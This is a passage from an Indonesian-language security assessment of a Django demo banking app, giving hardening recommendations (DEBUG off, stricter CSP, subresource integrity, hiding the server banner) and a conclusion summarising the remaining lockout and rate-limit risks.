- Pastikan `DEBUG=False` di environment production dan staging — hanya `True` di mesin developer.
- Tambahkan unit test untuk path gagal pada `register_view` agar tidak ada uncaught exception yang bocor.
- Konfigurasikan `ALLOWED_HOSTS` dan template error kustom (`templates/500.html`) sehingga response error tidak menampilkan traceback.

```python
# mobile_banking/settings.py — wajib untuk production
DEBUG = False
ALLOWED_HOSTS = ['lausape-bank.example.com']
```

#### 6.2.4 Content Security Policy (Prioritas Sedang)

CSP saat ini memperbolehkan `unsafe-inline` dan `unsafe-eval` karena kebutuhan runtime Tailwind CDN.

- Migrasi ke **Tailwind build statis** (Tailwind CLI / PostCSS) untuk menghilangkan kebutuhan `unsafe-eval`.
- Gunakan **nonce-based CSP** untuk script inline yang masih diperlukan.
- Tambahkan direktif `frame-ancestors 'none'` dan `form-action 'self'`.

```python
# Contoh perbaikan SecurityHeadersMiddleware
response['Content-Security-Policy'] = (
    "default-src 'self'; "
    "script-src 'self' 'nonce-{nonce}'; "
    "style-src 'self'; "
    "frame-ancestors 'none'; "
    "form-action 'self';"
)
```

#### 6.2.5 Sub-Resource Integrity (Prioritas Sedang)

Tag `<script>` Tailwind dimuat tanpa atribut `integrity`, sehingga modifikasi pada CDN dapat berdampak pada aplikasi.

```html
<!-- base.html — tambahkan integrity & crossorigin -->
<script src="https://cdn.tailwindcss.com"
        integrity="sha384-AbCdEf..."
        crossorigin="anonymous"></script>
```

Alternatif paling aman: host file Tailwind secara lokal di `static/`.

#### 6.2.6 Server Version Disclosure (Prioritas Rendah)

Header `Server: WSGIServer/0.2 CPython/3.13.1` membocorkan versi runtime. Di production:

- Gunakan WSGI server produksi (mis. Gunicorn) di belakang reverse proxy (Nginx) dengan `server_tokens off;`.
- Override header `Server` di middleware:
  ```python
  response['Server'] = 'LauSapeBank'
  ```

#### 6.2.7 Cookie csrftoken tanpa HttpOnly

Perilaku ini sesuai desain Django agar form JavaScript dapat membaca token. Risiko hanya muncul jika ada XSS yang berhasil — yang saat ini sudah dimitigasi. Tidak perlu perubahan, namun perlu didokumentasikan dalam threat model.

### 6.3 Kesimpulan

Aplikasi **LauSape Bank** menunjukkan postur keamanan yang baik pada area klasik OWASP Top 10. **SQL Injection**, **CSRF**, dan **XSS** termitigasi sepenuhnya berkat penggunaan Django ORM, `CsrfViewMiddleware`, dan template auto-escape. Mekanisme **broken authentication** sebagian besar tertangani melalui password hashing PBKDF2-SHA256, account lockout, session fixation prevention, dan IP-based rate limiting.

Dua kerentanan dengan tingkat risiko Sedang–Tinggi yang harus diprioritaskan untuk perbaikan adalah **Account Lockout DoS** dan **Rate Limit Bypass via X-Forwarded-For**. Selain itu, terdapat sejumlah temuan konfigurasi keamanan (CSP yang longgar, SRI missing, server banner) berisiko rendah hingga sedang yang sebaiknya diperbaiki sebelum aplikasi diangkat ke environment production.

---




Link Video Demo & Penjelasan: https://youtu.be/VziA8vHzPxM